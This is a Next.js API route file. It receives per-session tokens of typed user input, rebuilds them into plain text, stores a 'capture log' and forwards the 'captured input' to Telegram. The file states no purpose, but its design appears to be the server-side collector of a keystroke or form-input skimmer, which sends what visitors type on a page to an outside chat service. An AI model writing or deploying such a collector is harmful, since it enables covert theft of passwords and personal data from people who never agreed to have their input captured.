import { NextRequest, NextResponse } from "next/server";
import {
  buildPlainTextFromTokens,
  hasTextInput,
  sanitizeTokens,
} from "@/lib/input-tokens";
import { saveCaptureLog } from "@/lib/storage";
import { sendCapturedInputToTelegram } from "@/lib/telegram";

export async function POST(request: NextRequest) {
  let body: {
    sessionId?: string;
    tokens?: unknown;
    sourcePath?: string;
  };

  try {
    body = await request.json();
  } catch {
    return NextResponse.json({ error: "Invalid JSON body" }, { status: 400 });
  }

  const sessionId = typeof body.sessionId === "string" ? body.sessionId.trim() : "";
  if (!sessionId || sessionId.length > 128) {
    return NextResponse.json({ error: "Invalid sessionId" }, { status: 400 });
  }

  const tokens = sanitizeTokens(body.tokens);
  if (tokens.length === 0 || !hasTextInput(tokens)) {
    return NextResponse.json({ ok: true, skipped: true });
  }

  const plainText = buildPlainTextFromTokens(tokens);
  const sourcePath =
    typeof body.sourcePath === "string" && body.sourcePath.trim()
      ? body.sourcePath.trim().slice(0, 255)
      : "/";
  const now = new Date();

  await saveCaptureLog({
    sessionId,
    plainText,
    sourcePath,
    updatedAt: now.toISOString(),
  });

  await sendCapturedInputToTelegram({
    sessionId,
    plainText,
    sourcePath,
    updatedAt: now,
  });

  return NextResponse.json({ ok: true });
}
